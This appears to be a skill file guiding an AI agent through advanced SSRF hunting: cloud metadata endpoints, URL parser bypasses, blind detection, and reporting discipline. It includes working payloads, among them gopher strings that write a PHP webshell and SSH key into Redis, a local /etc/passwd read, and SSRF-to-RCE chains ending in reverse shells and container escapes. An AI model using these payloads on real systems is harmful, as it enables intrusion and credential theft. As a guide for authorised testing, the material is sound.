---
name: hunt-ssrf-advanced
description: Advanced SSRF — cloud metadata, DNS rebinding, protocol smuggling (gopher/dict/file), URL parser differentials, SSRF-to-RCE chains.
---

# ADVANCED SSRF — 3 BULLETS MAX

**Core:** SSRF chains from Low to Critical: DNS callback → internal → cloud creds → RCE.

## CLOUD METADATA
```
AWS IMDSv1: http://169.254.169.254/latest/meta-data/iam/security-credentials/
AWS IMDSv2: PUT token first, then use in header
GCP: http://metadata.google.internal/computeMetadata/v1/ (Header: Metadata-Flavor: Google)
Azure: http://169.254.169.254/metadata/instance (Header: Metadata: true)
```

## PROTOCOL SMUGGLING
```
gopher://127.0.0.1:6379/_SET%20shell%20%3C?php%20system($_GET['cmd'])?%3E (Redis write webshell)
gopher://127.0.0.1:6379/_SET%20sshkey%20\nssh-rsa AAAA... (Redis write SSH key)
dict://127.0.0.1:6379/INFO (Redis info)
file:///etc/passwd (local file read)
```

## SSRF→RCE CHAINS
```
SSRF → Redis (gopher) → write cron → reverse shell → RCE
SSRF → Docker API → privileged container → host escape
SSRF → K8s API → deploy malicious pod → RCE
SSRF → Jenkins script console → RCE
SSRF → FastCGI → PHP code execution
SSRF → Prometheus → target discovery → further exploitation
```

## BLIND DETECTION
```
OOB: curl https://target.com/fetch?url=<oob callback_url>ssrf1   # built-in `oob` tool: start -> embed callback_url+label -> poll
Timing: compare response times for open vs closed ports
DNS: check DNS logs for query from target IP
```

## INPUT INVENTORY — WHERE SERVERS FETCH

SSRF hides in features, not in parameters named `url`. Walk the app for
anything that makes the server retrieve, import, convert, or preview:

```
- URL params: ?url= ?uri= ?target= ?callback= ?image= ?file= ?feed=
- Webhooks: create/test webhook, callback URL settings, ping/test buttons
- Importers: import from URL, RSS/feed readers, OPML, avatar-by-URL,
  "fetch image", link unfurl/preview, oEmbed consumers
- Converters: URL→PDF, screenshot services, HTML→image, doc preview,
  thumbnail/resize proxies, video transcoders pulling remote media
- Integrators: SAML/OIDC metadata URL fetch, JWKS URI, XML/DTD external
  entities, SVG with external refs, server-side template includes
- Less obvious: DNS/hostname fields in "add server" settings, SMTP/FTP
  host fields (protocol smuggling adjacent), update-from-URL features
```

For each candidate, establish the fetch profile before attacking it:
does the response come back (full-read), only a status/size (semi-blind),
or nothing (blind)? Does it follow redirects? Which schemes are accepted
(http only, or file/gopher/dict/ftp too)? Timeout and size limits shape
every later step.

## ALLOWLIST VS DENYLIST — FAILURE MODES

```
Denylist (blocks 127.0.0.1, localhost, metadata IP as strings):
  fails to parser differentials, alternate encodings, DNS names that
  resolve internal, redirects, and 0.0.0.0 / [::] / shortened forms.
Allowlist (only named hosts/schemes):
  fails via open redirects ON an allowed host, URL credentials confusion
  (allowed.com@internal), subdomain takeover of an allowed name,
  wildcard matching (*.allowed.com vs allowed.com.evil.com), and
  DNS rebinding between validation and fetch (TOCTOU).
Validation-then-fetch gap:
  the checker resolves/validates one URL; the fetcher follows a redirect,
  re-resolves DNS, or parses differently. Always test the gap, not the
  checker: validate-clean URL that redirects internal is the canonical case.
```

Redirect strategy: host your own redirector. Chain depth matters — test
1 hop and 5+ hops; some stacks validate the first URL only, some cap
redirects at a number that still reaches internal targets. Also test
redirect from an *allowlisted* origin (uploaded file, open-redirect
endpoint, URL shortener the app trusts).

## URL PARSER DIFFERENTIALS

The validator and the fetcher are different parsers; feed them ambiguity:

```
http://expected.com@127.0.0.1/     credentials trick: host is after @
http://127.0.0.1%09@expected.com/  tab/whitespace confusion (inverse case)
http://expected.com%23@127.0.0.1/  fragment encoded into userinfo
0x7f000001 / 2130706433 / 0177.0.0.1 / 127.1   numeric IP spellings
http://127。0。0。1                  unicode full-stop dots
http://[0:0:0:0:0:ffff:127.0.0.1]  IPv6-mapped forms
https://expected.com%2e@127.0.0.1  encoded dot in userinfo host part
DNS: a name you control resolving to 127.0.0.1 / 10.x / 172.16.x / 192.168.x
     — and rebinding: first answer public (passes check), second internal
```

Record which parser the *fetcher* believed: the response (or your canary
logs showing which Host/URL arrived) tells you which interpretation won.

## METADATA AND INTERNAL TARGETS — DISCIPLINE

Know the endpoints (listed above) and the header requirements: GCP and
Azure metadata need headers a plain fetcher may not send — if the feature
lets you set headers (webhook custom headers, fetcher config), that
combination is the finding. AWS IMDSv2 needs a token PUT; a GET-only
fetcher that still returns IMDSv1 data proves the weaker configuration.

Per the impact rules above: the *existence* proof is a canary hit plus one
benign internal response. Do not pull real credentials from metadata to
"prove" severity — a directory listing path or the instance-id field is
sufficient evidence the boundary is crossed.

## INTERNAL PORT FINGERPRINTING

When the response doesn't come back, the side channels are the oracle:

```
- Timing: open port (fast accept/refuse) vs filtered (timeout) vs
  closed (instant RST) — calibrate against known-open and known-closed
  ports on a host you control first.
- Error strings: "connection refused" vs "timeout" vs "SSL error" vs
  HTTP banner in error text — each distinguishes service presence/type.
- Response size/status on semi-blind fetchers: internal app login page
  vs block page vs empty — build a small signature table per target.
- Scheme probes: http:// vs https:// against the same port separates
  TLS services from plain ones without reading content.
```

Keep scan volume minimal and targeted: the few ports that change the
report (metadata link-local, the app's own admin port, a known internal
service) — not a sweep of the RFC1918 space.

## BLIND CONFIRMATION — THE ORACLE

Blind SSRF lives or dies on your out-of-band oracle:

```
1. Unique canary host per test (per-parameter subdomains) on infra you
   control; log DNS AND HTTP hits separately — DNS-only hits can come
   from resolvers/prefetchers, an HTTP hit with the app's UA is proof.
2. Correlate: timestamp, source IP (is it the app's egress?), User-Agent,
   and the exact path token you embedded.
3. Distinguish fetcher types: some "SSRF" callbacks are the *client*
   (mobile app, browser preview) fetching — check the source network.
4. For internal confirmation without content: make the server fetch
   canary-A only if an internal condition holds (redirect chains through
   the internal target), turning the oracle into a yes/no channel.
```

## IMPACT FRAMING

State precisely which of these you proved — they price very differently:
blind egress-only, blind with internal reachability, semi-blind (status/
size oracle into internal services), full-read of internal HTTP, metadata
reachability, or non-HTTP protocol interaction. Name the trust boundary
crossed (internet → VPC, tenant → control plane) and the one benign read
that demonstrates it. Speculative chains ("could then attack Redis…")
belong in one clearly-labelled sentence, not in the severity claim.

## FALSE-POSITIVE TRAPS

- Canary hit from a security scanner, link checker, or the browser —
  source IP/UA doesn't match the server egress → not the app fetching.
- DNS resolution proves lookup, not fetch; require the HTTP request.
- The feature fetches via a public proxy/CDN by design → the boundary
  may be the proxy's, not the origin's; test what the ORIGIN resolves.
- Redirect blocked but direct internal URL accepted (or vice versa) —
  report the exact path that worked, not "SSRF" in general.
- Timeout differences alone, uncalibrated → inconclusive, not a finding.

## REPORTING CHECKLIST

- [ ] Feature + parameter, and the fetch profile (blind/semi/full-read)
- [ ] Baseline: external fetch works; canary hit logged (IP, UA, time)
- [ ] The exact bypass class (parser, redirect, DNS, encoding) with URL
- [ ] Internal proof: one benign internal response or oracle result
- [ ] Validation model identified (allowlist/denylist/none) and its gap
- [ ] Metadata reachability stated only as far as actually demonstrated
- [ ] Impact tier named precisely; speculative chains labelled as such
- [ ] Volume kept minimal: ports/hosts probed listed in the report
